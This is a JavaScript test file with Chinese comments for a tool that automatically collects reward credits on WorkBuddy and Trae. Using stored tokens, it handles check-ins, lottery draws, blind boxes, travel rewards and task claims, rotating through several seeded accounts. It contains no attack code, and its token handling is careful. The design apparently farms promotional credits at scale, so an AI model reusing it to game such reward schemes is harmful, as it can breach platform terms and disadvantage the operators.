    // reward_credit 三处，firstCredit 的列表里**没有 plain credit** —— 只读它会把
    // "上游把积分挂在 credit 上"读成"没回结果"，又是一个假 0。
    { name: "金额挂在 plain credit 上",
      draw: { payload: { code: 0, credit: 7 } }, expect: /\+14/, credits: 14 },
    // 奖名的兜底：旧脚本是 `prize_name || name`，只读 prize_name 会漏掉后一种。
    { name: "奖名只有 name 兜底",
      draw: { payload: { code: 0, name: "谢谢参与" } }, expect: /上游只回奖名：谢谢参与/, credits: 0 },
  ];
  for (const c of cases) {
    const kv = fakeKv();
    seedWorkbuddy(kv);
    const stub = stubUpstream(wbIdleRoutes({
      "GET /v2/activity/growth/lottery/chances": { payload: { balance: 2 } },
      "POST /v2/activity/growth/lottery/draw": c.draw,
    }));
    try {
      const { summary } = await wbTick(kv);
      const msg = wbStep(summary, 'lottery').message;
      assert.match(msg, c.expect, `${c.name}：${msg}`);
      assert.ok(!/\+0\b/.test(msg), `${c.name} 拿 +0 冒充了没中奖：${msg}`);
      assert.equal(wbView(summary).credits, c.credits, `${c.name} 的积分不该是编出来的`);
    } finally { stub.restore(); }
  }
});

test("[workbuddy] 派发成功以响应为准报地点与时长，不是我们自己挑的那个", async () => {
  // 旧脚本 worker.js:608-610 就是这么做的：从 depart 的响应里读 location.name 与
  // duration_hours（「派 Buddy 去XX（X 小时后回）」）。响应里的地点是**上游确认过**的，
  // 时长更是只有响应里才有 —— 只报配置里那个名字等于丢掉一半信息。
  const kv = fakeKv();
  seedWorkbuddy(kv);
  const stub = stubUpstream(wbIdleRoutes({
    "GET /v2/activity/growth/buddy/travel/status": { payload: { state: "idle" } },
    "GET /v2/activity/growth/buddy/travel/config": { payload: { locations: [{ id: "loc-1", name: "甲" }] } },
    "POST /v2/activity/growth/buddy/travel/depart": { payload: { location: { id: "loc-9", name: "乙" }, duration_hours: 4 } },
  }));
  try {
    const { summary } = await wbTick(kv);
    const msg = wbStep(summary, 'travel').message;
    assert.match(msg, /乙（4 小时后回）/, `该以上游响应为准：${msg}`);
    assert.ok(!msg.includes("甲"), `报的还是配置里那个名字：${msg}`);
  } finally { stub.restore(); }
});

test("[workbuddy] 开盲盒要报出开出的是什么（名字+品质）", async () => {
  // 每开一次真扣 10 点能量，日志只写「+3」看不出这 10 点花得值不值。
  // 旧脚本报的就是「名字(品质)」（worker.js:665）。
  const kv = fakeKv();
  seedWorkbuddy(kv);
  const stub = stubUpstream(wbIdleRoutes({
    "GET /v2/activity/growth/buddy/quota": { payload: { affordable: 2, max_open_count: 2 } },
    "POST /v2/activity/growth/buddy/open": {
      payload: { code: 0, results: [{ credit: 3, instance: { name: "摸鱼喵", rarity: "SSR" }, template: { name: "暴富喵", rarity: "R" } }] },
    },
  }));
  try {
    const { summary } = await wbTick(kv);
    const msg = wbStep(summary, 'blindbox').message;
    assert.match(msg, /摸鱼喵\(SSR\)/, `没报出开出了什么：${msg}`);
    assert.ok(!msg.includes("暴富喵"), `instance 有名字时不该退回 template 的：${msg}`);
  } finally { stub.restore(); }
});

test("[workbuddy] 签到步补报今日到账 / 连签天数 / 累计积分", async () => {
  // 这几个字段与 active / today_checked_in 在**同一份状态响应**里
  // （旧脚本 worker.js:525-543 的 pickStatus / alreadyReport 读的就是它们），
  // 多报不多花一次请求 —— 而它们正是"这号到底签成什么样"的依据。
  const kv = fakeKv();
  seedWorkbuddy(kv);
  const stub1 = stubUpstream(wbIdleRoutes({
    "POST /v2/billing/meter/checkin-activity-status": wbStatus({ today_checked_in: true, today_credit: 100, streak_days: 3, total_credits: 1234 }),
  }));
  try {
    const msg = wbView((await wbTick(kv)).summary).steps[0].message;
    assert.match(msg, /今日已签到/, msg);
    assert.match(msg, /今日 \+100/, msg);
    assert.match(msg, /连签 3 天/, msg);
    assert.match(msg, /累计 1234 积分/, msg);
  } finally { stub1.restore(); }

  // 真领到那条路径：连签与累计来自"领完再读一次"的那份状态（领取接口只回 credit）
  const kv2 = fakeKv();
  seedWorkbuddy(kv2);
  const stub2 = stubUpstream(wbIdleRoutes({
    "POST /v2/billing/meter/checkin-activity-status": wbStatus({ today_checked_in: false, streak_days: 4, total_credits: 1334 }),
    "POST /v2/billing/meter/daily-checkin": { payload: { credit: 100 } },
  }));
  try {
    const msg = wbView((await wbTick(kv2)).summary).steps[0].message;
    assert.match(msg, /签到 \+100/, msg);
    assert.match(msg, /连签 4 天/, msg);
    assert.match(msg, /累计 1334 积分/, msg);
  } finally { stub2.restore(); }
});

test("[workbuddy] 顶层字段是 null 时要能穿透到包装层取到真值", async () => {
  // dig 命中 null/undefined 时必须穿透到包装层：{state:null, data:{state:"arrived"}}
  // 若读出 null，travel 走不进"到站领奖"分支，一次能白拿的到站礼物无声过期，
  // 而界面上看不出任何异常 —— 这正是最难发现的一类偏差。
  assert.equal(wbApi.dig({ state: null, data: { state: "arrived" } }, "state"), "arrived");
  assert.equal(wbApi.dig({ active: null, data: { active: true } }, "active"), true);
  // 顶层给 0 不该被跳过：dig 的职责是"取到那个值"，把 0 当成"没给"是 firstCredit 的活。
  // 混进 dig 会毁掉 active:false / today_checked_in:false 这类判据 —— 那两个 0/false 是有意义的。
  assert.equal(wbApi.dig({ credit: 0, data: { credit: 9 } }, "credit"), 0, "dig 遇到 0 就返回，跳过 0 会毁掉 active:false 的判据");
  // 包装层里没有才是真的没有
  assert.equal(wbApi.dig({ state: null, data: { other: 1 } }, "state"), null);

  const kv = fakeKv();
  seedWorkbuddy(kv);
  const stub = stubUpstream(wbIdleRoutes({
    "GET /v2/activity/growth/buddy/travel/status": { payload: { state: null, data: { state: "arrived", record_id: "rec-n" } } },
    "POST /v2/activity/growth/buddy/travel/claim": { payload: { reward_credit: 8 } },
    "GET /v2/activity/growth/buddy/travel/config": { payload: { locations: [{ id: "loc-1", name: "甲" }] } },
    "POST /v2/activity/growth/buddy/travel/depart": { payload: { ok: true } },
  }));
  try {
    const { summary } = await wbTick(kv);
    const travel = wbStep(summary, 'travel');
    assert.match(travel.message, /\+8/, `顶层 null 让到站礼物没领到（${travel.status}：${travel.message}）`);
    assert.equal(stub.seen.filter((r) => r.path.endsWith("/buddy/travel/claim")).length, 1, "到站了却没发领取请求");
    // 实测形状：到站领取**要带一个空的 JSON 体** —— 前端是 axios 的 `e.post(url, {})`，
    // 那会发出字面 `{}`，不是"没有体"。别和 tasks/{code}/claim 搞混：那个前端连第二参都没传，
    // 两边形状不同（见下方「claim 不该带请求体」那条）。
    const claimReq = stub.seen.find((r) => r.path.endsWith("/buddy/travel/claim"));
    assert.equal(claimReq.body, "{}", `到站领取该带一个空的 JSON 体，实际 ${claimReq.body}`);
  } finally { stub.restore(); }
});

test("[workbuddy] 到站领完礼物就接着派下一趟，不等下一轮", async () => {
  // 礼物已经到手（积分已发），派新行程只是开下一程，顶不掉任何东西；
  // 而串行等一轮等于白丢小半天（一趟行程以小时计）。这条锁住"同趟派发"。
  const kv = fakeKv();
  seedWorkbuddy(kv);
  const stub = stubUpstream(wbIdleRoutes({
    "GET /v2/activity/growth/buddy/travel/status": { payload: { state: "arrived" } },
    "POST /v2/activity/growth/buddy/travel/claim": { payload: { reward_credit: 8 } },
    "GET /v2/activity/growth/buddy/travel/config": { payload: { locations: [{ id: "loc-1", name: "甲" }] } },
    "POST /v2/activity/growth/buddy/travel/depart": { payload: { ok: true } },
  }));
  try {
    const { summary } = await wbTick(kv);
    const travel = wbStep(summary, 'travel');
    assert.equal(travel.status, "claimed", `领完该接着派、并当天收工（${travel.status}：${travel.message}）`);
    assert.match(travel.message, /\+8/, travel.message);
    assert.match(travel.message, /甲/, `没报出派到哪：${travel.message}`);
    const seq = stub.seen.filter((r) => r.path.includes("/travel/")).map((r) => r.path.split("/").pop());
    assert.deepEqual(seq, ["status", "claim", "config", "depart"], `顺序不对：${seq.join(" → ")}`);
    assert.equal(wbView(summary).credits, 8, "礼物积分要记上");
  } finally { stub.restore(); }
});

test("[workbuddy] 旅行在途当天收工：派完就不再轮询，到站礼物留到明天", async () => {
  // traveling 现在返回 claimed（SETTLED），当天不再排队、不再每 30 分钟读状态。
  // 之前返回 waiting，每轮都白读一次 travel/status，到站礼物留到第二天领更省。
  const kv = fakeKv();
  seedWorkbuddy(kv);
  const stub = stubUpstream(wbIdleRoutes());     // travel/status 默认就是 traveling
  try {
    const first = await wbTick(kv, cst(10));
    assert.equal(wbStep(first.summary, 'travel').status, "claimed");

    const before = stub.seen.length;
    const lock = [...kv.store.keys()].find((k) => k.startsWith("v1:lock:workbuddy:"));
    if (lock) kv.store.delete(lock);
    const second = await wbTick(kv, cst(10, 31));

    assert.equal(second.summary.ran, 0, "当天收工后下一轮不该再排队");
    assert.equal(stub.seen.length, before, "当天收工后下一轮不该再打上游");
  } finally { stub.restore(); }
});

test("[workbuddy] daily_limit_reached 是 travel 唯一当天收工的情况", async () => {
  const kv = fakeKv();
  seedWorkbuddy(kv);
  const stub = stubUpstream(wbIdleRoutes({
    "GET /v2/activity/growth/buddy/travel/status": { payload: { state: "idle", daily_limit_reached: true } },
  }));
  try {
    const first = await wbTick(kv, cst(10));
    assert.equal(wbStep(first.summary, 'travel').status, "inactive");

    const before = stub.seen.length;
    const lock = [...kv.store.keys()].find((k) => k.startsWith("v1:lock:workbuddy:"));
    if (lock) kv.store.delete(lock);
    const second = await wbTick(kv, cst(10, 31));
    assert.equal(second.summary.ran, 0, "收工之后账号当天不该再排队");
    assert.equal(stub.seen.length, before, "收工之后当天不该再打上游");
  } finally { stub.restore(); }
});

test("[workbuddy] depart 被拒按上游的说法分流：趟数用尽是收工、已在途不是失败", async () => {
  // 上游对 depart 的拒绝只有消息文本（前端也是按这几条英文短语给用户提示的）。
  // 把"限流"和"幂等应答"读成失败，就是 accept 那次的同一个毛病。
  const cases = [
    { name: "429 + daily limit → 活动未开（今天真的完了）", reject: { status: 429, payload: { msg: "daily limit reached" } }, expect: "inactive" },
    { name: "already traveling → 成功领取（幂等应答，当天收工）", reject: { status: 400, payload: { msg: "already traveling" } }, expect: "claimed" },
  ];
  for (const c of cases) {
    const kv = fakeKv();
    seedWorkbuddy(kv);
    const stub = stubUpstream(wbIdleRoutes({
      "GET /v2/activity/growth/buddy/travel/status": { payload: { state: "idle" } },
      "GET /v2/activity/growth/buddy/travel/config": { payload: { locations: [{ id: "loc-1", name: "甲" }] } },
      "POST /v2/activity/growth/buddy/travel/depart": c.reject,
    }));
    try {
      const { summary } = await wbTick(kv);
      const travel = wbStep(summary, 'travel');
      assert.equal(travel.status, c.expect, `${c.name} —— 实际 ${travel.status}：${travel.message}`);
    } finally { stub.restore(); }
  }
});

test("[workbuddy] 地点不可用就换下一个；最坏形态恰好花掉声明的 cost 5", async () => {
  // 固定拿 locations[0] 去撞，那个地点一被下线就会每轮都失败。
  // 顺带把 cost 钉住：1 读状态 + 1 领奖 + 1 读配置 + 2 派发 = 5，低估会让账本真的花超。
  const kv = fakeKv();
  seedWorkbuddy(kv);
  let departs = 0;
  const stub = stubUpstream(wbIdleRoutes({
    "GET /v2/activity/growth/buddy/travel/status": { payload: { state: "arrived" } },
    "POST /v2/activity/growth/buddy/travel/claim": { payload: { reward_credit: 8 } },
    "GET /v2/activity/growth/buddy/travel/config": { payload: { locations: [{ id: "loc-1", name: "甲" }, { id: "loc-2", name: "乙" }] } },
    "POST /v2/activity/growth/buddy/travel/depart": () => {
      departs += 1;
      return departs === 1 ? { status: 400, payload: { msg: "location not available" } } : { payload: { ok: true } };
    },
  }));
  try {
    const { summary } = await wbTick(kv);
    const travel = wbStep(summary, 'travel');
    const tried = stub.seen.filter((r) => r.path.endsWith("/travel/depart")).map((r) => JSON.parse(r.body).location_id);
    assert.deepEqual(tried, ["loc-1", "loc-2"], `没换地点：${JSON.stringify(tried)}`);
    assert.equal(travel.status, "claimed", travel.message);
    assert.match(travel.message, /乙/, `没报出换到了哪个地点：${travel.message}`);
    assert.equal(travel.over, 0, `实际请求数超出声明的 cost：超支 ${travel.over}`);
    assert.equal(stub.seen.filter((r) => r.path.includes("/travel/")).length, 5, "最坏形态该是 5 次请求");
  } finally { stub.restore(); }
});

test("[workbuddy] 一轮开几个盲盒由上游 max_open_count 决定，不是本地写死的 5", async () => {
  const kv = fakeKv();
  seedWorkbuddy(kv);
  // affordable 给 500（能量很多），但上游说单轮只许开 2 个 —— 上限必须听上游的
  const stub = stubUpstream(wbIdleRoutes({
    "GET /v2/activity/growth/buddy/quota": { payload: { affordable: 500, max_open_count: 2 } },
    "POST /v2/activity/growth/buddy/open": { payload: { code: 0, results: [{ instance: { credit: 5 } }] } },
  }));
  try {
    const { summary } = await wbTick(kv);
    const blindbox = wbStep(summary, 'blindbox');
    // affordable 500 但只开 2 个：剩下的下轮继续，所以是 partial 而不是 claimed
    assert.equal(blindbox.status, "partial");
    assert.match(blindbox.message, /开 2 个/, `没听上游的上限：${blindbox.message}`);
    assert.equal(stub.seen.filter((r) => r.path.endsWith("/buddy/open")).length, 2, "能量 500 时不该按本地 5 个开满");

    // 上游没给 max_open_count 时回落到本地常量，不能因为读不到就放开手（每开一个真扣 10 能量）
    const kv2 = fakeKv();
    seedWorkbuddy(kv2, "wb-nocap");
    const stub2 = stubUpstream(wbIdleRoutes({
      "GET /v2/activity/growth/buddy/quota": { payload: { affordable: 500 } },
      "POST /v2/activity/growth/buddy/open": { payload: { code: 0, results: [{ instance: { credit: 5 } }] } },
    }));
    try {
      const { summary: s2 } = await wbTick(kv2);
      assert.equal(stub2.seen.filter((r) => r.path.endsWith("/buddy/open")).length, 5, "读不到上限时该回落到本地常量 5");
    } finally { stub2.restore(); }
  } finally { stub.restore(); }
});

test("[workbuddy] 上游把 max_open_count 放大时，本地的每轮上限必须仍然生效", async () => {
  // cost 声明的是 1 + OPENS_PER_ROUND = 6，而它是**准入判据**（budget.fits(step.cost)）。
  // want 若跟着上游的 max_open_count 一起放大，这一步就会发出远超预约的请求数：
  // 撞上自限 45 之后 trackedFetch 拒答，该步被 catch 成「失败」，而且同轮排在后面的
  // 账号全部拿不到额度。上游明天把上限从 5 改成 50 是它的自由，但账本是我们自己的。
  // 上面那条测试只守"上游给 2 就开 2"，这条守的是反方向 —— 两条合起来才把 min() 夹住。
  const kv = fakeKv();
  seedWorkbuddy(kv);
  const stub = stubUpstream(wbIdleRoutes({
    "GET /v2/activity/growth/buddy/quota": { payload: { affordable: 500, max_open_count: 50 } },
    "POST /v2/activity/growth/buddy/open": { payload: { code: 0, results: [{ instance: { credit: 5 } }] } },
  }));
  try {
    const { summary } = await wbTick(kv);
    const blindbox = wbStep(summary, 'blindbox');
    const opens = stub.seen.filter((r) => r.path.endsWith("/buddy/open")).length;
    assert.equal(opens, 5, `上游给 50 时开了 ${opens} 个 —— 超过本地每轮上限 5，账本会真的花超`);
    assert.ok(!/额度已用尽/.test(blindbox.message), `撞上预算闸了：${blindbox.message}`);
    assert.notEqual(blindbox.status, "error", `盲盒被记成失败：${blindbox.message}`);
    // affordable 还剩很多，所以如实报 partial、下一轮接着开 —— 顺延语义没有被破坏
    assert.equal(blindbox.status, "partial");
  } finally { stub.restore(); }
});

test("[workbuddy] 一轮装不下 6 步时整步顺延，下一轮接着做而不是重做", async () => {
  const kv = fakeKv();
  seedWorkbuddy(kv);
  const stub = stubUpstream(wbIdleRoutes({
    "POST /v2/billing/meter/checkin-activity-status": wbStatus(),
    "POST /v2/billing/meter/daily-checkin": { payload: { credit: 100 } },
  }));
  try {
    // 账本只数外部请求（KV 走自己的 1000 额度，不占这个池子）。
    // 额度给 4：够付签到那一步（cost 4，实际花 2 次请求：读状态 + 领取），
    // 但付不起 travel（cost 4，2+4=6 > 4）→ 后 6 步整步顺延。
    const first = await wbTick(kv, cst(10), 4);
    const view = wbView(first.summary);
    assert.equal(view.steps[0].status, "claimed");
    const deferred = view.steps.filter((s) => s.status === "deferred" || s.status === "skipped");
    assert.ok(deferred.length >= 5, `装不下的步骤该整步顺延，实际只有 ${deferred.length} 条`);
    assert.equal(schedEntryOf(kv, "workbuddy", "wb-77002").resumable, true, "没做完的轮次必须可接续");
    assert.equal(stub.seen.filter((r) => r.path.endsWith("/daily-checkin")).length, 1, "签到不能被做两次");

    kv.calls.length = 0;
    const lock = [...kv.store.keys()].find((k) => k.startsWith("v1:lock:workbuddy:"));
    if (lock) kv.store.delete(lock);
    const second = await wbTick(kv, cst(10, 31), 45);
    const steps2 = wbView(second.summary).steps;
    assert.equal(steps2[0].reused, true, "已完成的签到步骤该复用，不再打上游");
    assert.equal(stub.seen.filter((r) => r.path.endsWith("/daily-checkin")).length, 1, "复用轮不该再领一次");
    assert.ok(steps2.slice(1).some((s) => !["deferred", "skipped"].includes(s.status)), "后面的步骤这轮该真的开始做");
  } finally { stub.restore(); }
});

test("[workbuddy] 续期只写一次盘：6 个步骤共用同一个新串不能写 6 回", async () => {
  const kv = fakeKv();
  seedWorkbuddy(kv, "wb-rot", { expiresAt: cst(10) + 600 });   // 只剩 10 分钟 → 必然触发续期
  let refreshed = 0;
  const stub = stubUpstream({
    ...wbIdleRoutes(),
    "POST /v2/plugin/auth/token/refresh": () => {
      refreshed += 1;
      return { payload: { access_token: mkJwt({ sub: "wb-rot", exp: cst(200) }), refresh_token: "rt-wb-ROTATED", expires_in: 864000 } };
    },
  });
  try {
    const { summary } = await wbTick(kv);
    assert.equal(refreshed, 1, "续期发生了一次以上：新票被自己换掉了");
    assert.equal(JSON.parse(kv.store.get("v1:acct:workbuddy:wb-rot")).cred.refreshToken, "rt-wb-ROTATED");
    // 1 次续期 + 1 次读 + 1 次写 = 3 次额外开销，写回次数从 kv 调用节奏上可查
    assert.ok(!everyWbLog(kv).includes("rt-wb-ROTATED"), "新 refresh_token 进了日志");
    assert.ok(summary.plan.length === 1);
  } finally { stub.restore(); }
});

test("[workbuddy] 续期响应里的 access_token 不是字符串时不能当票用", async () => {
  // 上游给的是字符串。万一哪天它把 access_token 换成对象，String(token) 会得到
  // 字面量 "[object Object]" —— 而它会被写进 cred 并当 Bearer 发出去，
  // 变成一次注定 401 的续期，还白烧掉那张一次性 refresh_token。
  const kv = fakeKv();
  seedWorkbuddy(kv, "wb-obj", { expiresAt: cst(10) + 600 });
  const stub = stubUpstream(wbIdleRoutes({
    "POST /v2/plugin/auth/token/refresh": () => ({ payload: { access_token: { nested: "obj" }, expires_in: 86400 } }),
  }));
  try {
    const { summary } = await wbTick(kv);
    const cred = JSON.parse(kv.store.get("v1:acct:workbuddy:wb-obj")).cred;
    assert.notEqual(cred.accessToken, "[object Object]", "不能把对象字面量当票存下来");
    assert.match(cred.accessToken, /^eyJ/, `该保留原票而不是换掉它，实际：${cred.accessToken.slice(0, 20)}`);
    // 旧票还没过期，所以本轮照常跑完（只是不换票）—— 这是对的：
    // 续期失败不该把一个本来能用的账号判成 login_required。
    assert.equal(wbStep(summary, 'checkin').status, "already", "续期失败不该影响还没过期的旧票");
  } finally { stub.restore(); }
});

function everyWbLog(kv) {
  return logKeys(kv).map((k) => `${k}${kv.store.get(k)}${JSON.stringify(kv.metas.get(k) || {})}`).join("\n");
}

test("[workbuddy] 出口只有 copilot.tencent.com", async () => {
  const kv = fakeKv();
  const stub = stubUpstream(wbIdleRoutes());
  try {
    seedWorkbuddy(kv, "wb-plain");
    const { summary } = await wbTick(kv);
    assert.equal(wbView(summary).uid, "wb-plain");
    assert.ok(stub.seen.length > 0);
    assert.ok(stub.seen.every((r) => r.host === WB_HOST), `打出了白名单外的域名：${[...new Set(stub.seen.map((r) => r.host))].join(", ")}`);
    const header = stub.seen[0].headers;
    assert.match(header.Authorization, /^Bearer eyJ/);
    assert.equal(header["X-User-Id"], "wb-plain");
    assert.equal(header["X-Enterprise-Id"], undefined, "个人版不发企业头");
    assert.equal(header["X-Tenant-Id"], undefined);
  } finally { stub.restore(); }
});

test("[workbuddy] 新版桌面端加密票据（$wbEncrypted）不能解包，建号时报错", async () => {
  const kv = fakeKv();
  const env = envFor(kv);
  const wrapped = JSON.stringify({ $wbEncrypted: 1, envelope: "encrypted-content-not-a-jwt" });
  const resp = await hit("/account/workbuddy/new", {
    method: "POST", env, body: form({ pwd: PASSWORD, label: "加密票", accessToken: wrapped, refreshToken: "rt-1" }),
  });
  assert.equal(resp.status, 400, "加密票据建号应该返回 400 带错误，而不是 303 跳转");
  assert.match(resp.text, /取账号标识失败/, "错误应挂在凭据字段上");
  assert.match(resp.text, /加密票据|旧版客户端/, "错误提示应说明加密票据不能用");
});

test("[workbuddy] 加密票据在运行期也要说清是加密，不是一般「没有可用Token」", async () => {
  // 建号那道门只挡 accessToken；refreshToken 的格式没人校验。所以历史上可能存着
  // 一对加密票 —— 那种账号每轮第一步就触发续期，两次解包都拿不出东西。
  // 症状必须指向"加密"（病因），而不是"没有 Refresh Token"（让人去查错的那一栏）。
  const kv = fakeKv();
  kv.store.set("v1:tool:workbuddy", "{}");
  const wrapped = JSON.stringify({ $wbEncrypted: 1, envelope: "encrypted-content-not-a-jwt" });
  kv.store.set("v1:acct:workbuddy:wb-enc", JSON.stringify({
    label: "加密票存量号",
    cred: { accessToken: wrapped, refreshToken: wrapped, expiresAt: "0" },
    createdAt: 1, updatedAt: 1,
  }));
  kv.store.set("v1:schedidx:workbuddy", JSON.stringify({ day: null, entries: {} }));
  const stub = stubUpstream(wbIdleRoutes());
  try {
    const { summary } = await wbTick(kv);
    const msg = wbStep(summary, 'checkin').message;
    assert.match(msg, /加密/, `续期失败要说明是加密格式，实际：${msg}`);
    assert.match(msg, /旧版客户端/, "要给出可执行的下一步");
    assert.ok(!/没有可用的 Refresh Token/.test(msg),
      `别把加密票据说成"没有 Refresh Token"——那是错的方向：${msg}`);
    assert.equal(stub.seen.length, 0, "续期都没成功，不该往上游打请求");
  } finally { stub.restore(); }
});

test("[workbuddy] 粘贴变体（冒号后有空格 / 多行）也要认得出是加密格式", async () => {
  // 判据匹配的是带引号的键名，所以空格与换行都不该影响结果。
  for (const raw of [
    JSON.stringify({ $wbEncrypted: 1, envelope: "x" }),
    '{ "$wbEncrypted": 1, "envelope": "x" }',
    '{\n  "$wbEncrypted": 1,\n  "envelope": "x"\n}',
  ]) {
    assert.ok(wbApi.isEncrypted(raw), `认不出加密格式：${raw}`);
    assert.equal(wbApi.isEncrypted(mkJwt({ sub: "x", exp: cst(60) })), false, "明文 JWT 不该被判成加密");
  }
});

test("[workbuddy] 建号走真实入口：明文票据解出 uid 和到期时间", async () => {
  // "直接塞 KV"的测试测不到 uidOf：它是每家建号都要过的一道门，
  // 只有走 HTTP 建号才测得到它。
  const kv = fakeKv();
  const env = envFor(kv);
  const plain = mkJwt({ sub: "wb-plain-sub", exp: cst(60) });

  const first = await hit("/account/workbuddy/new", {
    method: "POST", env, body: form({ pwd: PASSWORD, label: "明文", accessToken: plain, refreshToken: "rt-1" }),
  });
  assert.equal(first.status, 303, first.text.match(/class="err">([^<]*)/)?.[1] || "");
  const plainSaved = JSON.parse(kv.store.get("v1:acct:workbuddy:wb-plain-sub"));
  assert.equal(Number(plainSaved.cred.expiresAt), cst(60), "明文票据要在建号时就解出到期时间");
});

test("[jwt] subjectOf 与 expiresAtOf 收的都是 JWT 原文", async () => {
  // 这两个 helper 都收"票"而不是"已解开的载荷"。误传载荷时 subjectOf 会解不出，
  // 但 expiresAtOf 会安静地返回 0 —— 表现是"每天白换一次票"，比报错更难查。
  // 所以两个都要有直接断言，不能只测一个好发现的那半。
  const token = mkJwt({ sub: "sub-a", uid: "sub-b", exp: 1790999999 });
  assert.equal(subjectOf(token), "sub-a");
  assert.equal(expiresAtOf(token), 1790999999);
  assert.equal(subjectOf("不是 JWT"), "");
  assert.equal(expiresAtOf("不是 JWT"), 0);
  assert.equal(expiresAtOf(mkJwt({ sub: "no-exp" })), 0, "没给 exp 要如实返回 0，不能猜一个未来时间");
});

// ═══════════ 三家接入的回归断言 ═══════════
// 这三条是"当前 146 条全绿也抓不到"的那三类：它们不是某个请求出错，而是系统静默地少做事。
// 断言全部写成不变量，而不是写成某一次探针的输出。

test("[审核P0-1] 预算只够一个账号时，排在后面的账号不许饿死", async () => {
  // 形状：WorkBuddy 单账号一轮 31 次（6 步 cost 之和），上限 45 → 每个 tick 只装得下 1 个。
  // 上游的机会/额度/任务都远多于一轮的上限，于是三个账号永远以 partial 收，
  // 永远 resumable（豁免 minIntervalSec 与 maxDaily）→ 谁在队首谁永远占满额度。
  const kv = fakeKv();
  const uids = ["wb-A", "wb-B", "wb-C"];
  for (const uid of uids) seedWorkbuddy(kv, uid);
  const many = (n, make) => Array.from({ length: n }, (_, i) => make(i));
  const stub = stubUpstream({
    "POST /v2/billing/meter/checkin-activity-status": wbStatus(),
    "POST /v2/billing/meter/daily-checkin": { payload: { credit: 100 } },
    "GET /v2/activity/growth/buddy/travel/status": { payload: { state: "traveling" } },
    "GET /v2/activity/growth/lottery/chances": { payload: { balance: 500 } },
    "POST /v2/activity/growth/lottery/draw": { payload: { credit: 5 } },
    "GET /v2/activity/growth/buddy/quota": { payload: { affordable: 500 } },
    "POST /v2/activity/growth/buddy/open": { payload: { code: 0, results: [{ credit: 3 }] } },
    "GET /v2/activity/growth/tasks": { payload: { tasks: many(50, (i) => ({ task_code: `t${i}`, progress: { current: 2, target: 1 }, accept_status: "completed", has_reward: true, reward_credit: 10 })) } },
    "POST /activity/growth/tasks/accept": { payload: { code: 0 } },
    "POST /activity/growth/tasks/t0/claim": { payload: { code: 0, already_claimed: false, credit: 10, energy: 5 } },
    "POST /activity/growth/tasks/t1/claim": { payload: { code: 0, already_claimed: false, credit: 10, energy: 5 } },
    "POST /activity/growth/tasks/t2/claim": { payload: { code: 0, already_claimed: false, credit: 10, energy: 5 } },
    "GET /v2/activity/growth/streak": { payload: { streak: { days: 15 } } },
  });
  try {
    const served = new Set();
    for (let i = 0; i < 12; i += 1) {
      const { summary } = await wbTick(kv, cst(8) + i * 1800);
      assert.equal(summary.ran >= 1, true, `t${i} 一个账号都没跑起来`);
      // "排进来了"不等于"干活了"：预算闸之前只挡账号、不挡步骤，
      // 一个账号可以整进步骤全 deferred 地过一遍 —— 日志、进度键、索引条目都有，
      // 但上游一个请求都没收到。只统计至少做成一步的那几轮。
      for (const a of planOf(summary, "workbuddy").accounts) {
        if (a.steps.some((s) => !s.reused && !["deferred", "skipped"].includes(s.status))) served.add(a.uid);
      }
    }
    for (const uid of uids) {
      assert.ok(served.has(uid), `${uid} 连一步都没做成过。饿死是静默的：不报错、不亮红条，`
        + `运行日志里每次都是 deferred，混在一堆正常顺延里看不出来`);
      const e = schedEntryOf(kv, "workbuddy", uid);
      assert.ok(e.lastAt > 0, `${uid} 从没被记为"真的做过事"（lastAt 未推进）`);
    }
  } finally { stub.restore(); }
});

test("[审核P0-2] 上游改发短票时，一轮的实际子请求不许越过预约上限", async () => {
  // refreshAheadSec 留空 → 兜底 7 天。上游若发 1 小时的短票，"还剩 7 天就别续"恒不成立，
  // 6 个步骤的 guard 会各换一次票：一次性票据一轮烧 6 张，多出的请求也没算进任何 cost。
  const kv = fakeKv();
  seedWorkbuddy(kv, "wb-A", { expiresAt: cst(10) + 300 });
  let refreshes = 0;
  const stub = stubUpstream({
    "POST /v2/plugin/auth/token/refresh": () => {
      refreshes += 1;
      return { payload: { access_token: mkJwt({ sub: "wb-A", exp: cst(11) }), refresh_token: `rt-${refreshes}`, expires_in: 3600 } };
    },
    ...wbIdleRoutes({
      "POST /v2/billing/meter/daily-checkin": { payload: { credit: 100 } },
      "GET /v2/activity/growth/lottery/chances": { payload: { balance: 0 } },
    }),
  });
  try {
    const { budget, summary } = await wbTick(kv);
    const view = wbView(summary);
    assert.equal(refreshes, 1, `一轮换出 ${refreshes} 张票：短票会把每个步骤都变成一次续期`);
    for (const step of view.steps) {
      assert.equal(step.over, 0, `${step.id} 实际超出 cost 预约 ${step.over} 次，累加起来会撞穿平台硬顶`);
    }
    assert.equal(budget.used <= budget.limit, true, `used=${budget.used} 已越过自限 ${budget.limit}：真实的 50 硬顶会掐死整轮，连累已跑完账号的收尾写入`);
    assert.equal(budget.over, 0);
  } finally { stub.restore(); }
});

test("[审核P1-3] 被换掉的旧串不许进任何出口（非 JWT 形态，堵住通用正则的运气）", async () => {
  // 旧串是"这一步之前手里的那把票"。三家的 api.js 都会就地改写 cred，所以内核事后
  // 拿到的 previous 已经是新值 —— 只有开跑前拍快照才抓得住它。
  // 用非 JWT 形态：否则 eyJ… 通用正则会把这次测试"意外救活"，测不到声明式脱敏那条路。
  const kv = fakeKv();
  const OLD = "OLD-OPAQUE-SECRET-9F3K";
  const uid = seedTrae(kv, "991009", { expiresAt: cst(10) + 60 });
  const rec = JSON.parse(kv.store.get(`v1:acct:trae:${uid}`));
  rec.cred.accessToken = OLD;
  kv.store.set(`v1:acct:trae:${uid}`, JSON.stringify(rec));
  const stub = stubUpstream({
    "POST /cloudide/api/v3/trae/oauth/ExchangeToken": { payload: { Result: { Token: mkJwt({ sub: "x", exp: cst(120) }), RefreshToken: "rt-brand-new", TokenExpireAt: cst(120) } } },
    "POST /trae/api/v2/ug/checkin_credits/status": statusOf(false, 0),
    // 上游把"你刚才带来的票"原样回显 —— 4xx 响应体的常见形态
    "POST /trae/api/v2/ug/checkin_credits/claim": { payload: { code: 0, message: `ok ${OLD}`, credits: 5 } },
    "POST /trae/api/v2/pay/ide_user_ent_usage": { payload: { user_entitlement_pack_list: [] } },
  });
  try {
    const { summary } = await traeTick(kv);
    assert.ok(JSON.parse(kv.store.get(`v1:acct:trae:${uid}`)).cred.refreshToken === "rt-brand-new", "前提：这次真的换了票");
    const runKey = [...kv.store.keys()].find((k) => k.startsWith("v1:run:trae:"));
    assert.ok(runKey, "前提：写了运行日志");
